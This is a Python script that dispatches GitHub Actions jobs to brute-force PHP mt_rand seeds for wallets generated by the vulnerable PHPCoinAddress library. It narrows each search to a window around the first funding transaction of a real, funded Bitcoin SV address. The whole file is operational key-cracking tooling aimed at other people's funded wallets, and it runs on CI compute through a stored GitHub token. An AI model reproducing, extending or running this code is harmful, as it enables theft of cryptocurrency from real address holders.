#!/usr/bin/env python3
"""Dispatch narrow PHPCoinAddress scans around each funded address' first tx.

The vulnerable PHPCoinAddress code calls mt_rand() without reseeding, so PHP
auto-seeds MT19937 from the request time (and pid).  In practice the seed is
within days of the address' first funding transaction.  Scanning a 30 day
window per address is ~2.6M seeds instead of 4.29B.
"""
import json, os, sys, time
import urllib.request

BASE = r"C:\opt\crypto\hunt\win\milksad_x"
OUT = r"C:\opt\crypto\gh\crypto-hunt\targets"
AL = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
ROOT = r"C:\opt\crypto"
REPO = "888LuckyCoin/crypto-hunt"
TOKEN = open(os.path.join(ROOT, "tools", "win", "gh_token.txt")).read().strip()

DAYS = int(sys.argv[1]) if len(sys.argv) > 1 else 30
MARGIN = 6 * 3600
DRY = "--dry" in sys.argv
GEN = "--gen" in sys.argv


def b58d(s):
    n = 0
    for ch in s:
        n = n * 58 + AL.index(ch)
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return b"\x00" * (len(s) - len(s.lstrip("1"))) + b


def h160(addr):
    raw = b58d(addr.strip())
    body = raw[:-4]
    import hashlib
    assert hashlib.sha256(hashlib.sha256(body).digest()).digest()[:4] == raw[-4:]
    return body[1:]


def api(path, body=None):
    req = urllib.request.Request(
        "https://api.github.com/repos/%s%s" % (REPO, path),
        data=json.dumps(body).encode() if body is not None else None,
        method="POST" if body is not None else "GET",
        headers={"Authorization": "Bearer " + TOKEN,
                 "Accept": "application/vnd.github+json",
                 "User-Agent": "hunt-pc",
                 "Content-Type": "application/json",
                 "X-GitHub-Api-Version": "2022-11-28"})
    with urllib.request.urlopen(req, timeout=120) as r:
        b = r.read()
    return json.loads(b.decode() or "{}") if b else {}


def main():
    tx = json.load(open(os.path.join(BASE, "bsv_first_tx.json")))
    loc = json.load(open(os.path.join(BASE, "funded_located.json")))
    jobs = []
    for addr, v in sorted(tx.items(), key=lambda kv: -(kv[1].get("first_time") or 0)):
        t = v.get("first_time")
        if not t:
            continue
        srcs = " ".join((loc.get(addr) or {}).get("src") or [])
        if "MT_RAND_PHP__PHPCoinAddress" not in srcs:
            print("skip (not phpold)", addr, srcs[:60])
            continue
        pref = h160(addr)[:8]
        name = "win_%s.pfx8" % addr
        path = os.path.join(OUT, name)
        if not DRY:
            with open(path, "wb") as f:
                f.write(pref)
        start = t - DAYS * 86400
        count = DAYS * 86400 + MARGIN
        jobs.append((addr, v["bal"], t, start, count, name))
    print("%d phpold windows of %d days" % (len(jobs), DAYS))
    for addr, bal, t, start, count, name in jobs:
        print(addr, bal, time.strftime("%Y-%m-%d %H:%M", time.gmtime(t)),
              "start", start, "count", count, name)
    if DRY or GEN:
        return
    for addr, bal, t, start, count, name in jobs:
        try:
            api("/actions/workflows/scan.yml/dispatches",
                {"ref": "main", "inputs": {"mode": "phpco16", "start": str(start),
                                           "count": str(count), "eb": "32", "pfx": name}})
            print("dispatched", addr, name, flush=True)
        except Exception as e:
            print("ERR", addr, e, flush=True)
        time.sleep(1.0)


if __name__ == "__main__":
    main()
